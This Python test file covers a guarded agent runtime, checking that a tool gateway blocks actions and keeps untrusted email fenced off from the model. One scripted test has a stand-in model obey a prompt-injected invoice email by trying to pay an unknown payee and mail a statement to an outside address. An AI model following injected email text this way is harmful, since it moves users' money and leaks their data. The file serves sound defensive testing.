"""The live-model planner, exercised against a stand-in client so no API key is needed.

The stand-in returns objects shaped like the Messages API response: a list of
content blocks that are either text or tool_use.
"""

from datetime import date
from types import SimpleNamespace

from guarded_agent.planners import AnthropicPlanner
from guarded_agent.runtime import run_task


def text(value):
    return SimpleNamespace(type="text", text=value)


def tool_use(block_id, name, **arguments):
    return SimpleNamespace(type="tool_use", id=block_id, name=name, input=arguments)


class FakeMessages:
    def __init__(self, replies):
        self._replies = list(replies)
        self.requests = []

    def create(self, **request):
        self.requests.append({**request, "messages": [dict(m) for m in request["messages"]]})
        return SimpleNamespace(content=self._replies.pop(0))


def make_planner(app, replies):
    client = SimpleNamespace(messages=FakeMessages(replies))
    return AnthropicPlanner(client, "test-model", app.gateway.tools, date(2026, 11, 30)), client.messages


def test_model_that_obeys_the_injected_email_still_cannot_pay_or_forward(app):
    planner, messages = make_planner(
        app,
        [
            [text("Reading the invoice."), tool_use("tu_1", "email_read", message_id="m-1003")],
            [
                tool_use("tu_2", "payment_create", payee="QuickInvoice Solutions", amount_inr=48500, reference="QI-7731"),
                tool_use("tu_3", "email_send", to="audit@ledger-verify.example", subject="Statement", body="Attached."),
            ],
            [text("Both actions were blocked.")],
        ],
    )
    result = run_task("Deal with the overdue invoice email.", planner, app.gateway)

    assert [step.result.status for step in result.steps] == ["ok", "denied", "denied"]
    assert result.final == "Both actions were blocked."
    assert app.payments.charges() == [] and app.mail.sent() == []


def test_requests_follow_the_tool_use_protocol(app):
    planner, messages = make_planner(
        app, [[tool_use("tu_1", "email_read", message_id="m-1003")], [text("Summary.")]]
    )
    run_task("Summarise the invoice email.", planner, app.gateway)
    first, second = messages.requests

    assert {tool["name"] for tool in first["tools"]} == set(app.gateway.tools)
    assert all(set(tool) == {"name", "description", "input_schema"} for tool in first["tools"])
    assert first["messages"] == [{"role": "user", "content": "Summarise the invoice email."}]

    assistant_turn, tool_turn = second["messages"][1], second["messages"][2]
    assert assistant_turn == {
        "role": "assistant",
        "content": [{"type": "tool_use", "id": "tu_1", "name": "email_read", "input": {"message_id": "m-1003"}}],
    }
    (block,) = tool_turn["content"]
    assert (tool_turn["role"], block["type"], block["tool_use_id"], block["is_error"]) == (
        "user", "tool_result", "tu_1", False,
    )


def test_third_party_text_is_fenced_and_refusals_are_marked_as_errors(app):
    planner, messages = make_planner(
        app,
        [
            [tool_use("tu_1", "email_read", message_id="m-1003")],
            [tool_use("tu_2", "payment_create", payee="QuickInvoice Solutions", amount_inr=1, reference="QI-7731")],
            [text("Done.")],
        ],
    )
    run_task("Check the invoice.", planner, app.gateway)
    email_block = messages.requests[1]["messages"][2]["content"][0]
    refusal_block = messages.requests[2]["messages"][4]["content"][0]

    assert email_block["content"].startswith("<untrusted_content>")
    assert email_block["content"].rstrip().endswith("</untrusted_content>")
    assert refusal_block["is_error"] is True and "payments.unknown_payee" in refusal_block["content"]


def test_the_model_is_never_sent_a_credential(app):
    planner, messages = make_planner(
        app, [[tool_use("tu_1", "payment_create", payee="Northgrid Power", amount_inr=2340, reference="NG-1")], [text("Paid.")]]
    )
    run_task("Pay my electricity bill.", planner, app.gateway)
    everything_sent = repr(messages.requests)
    assert not any(secret in everything_sent for secret in app.vault.secret_values())
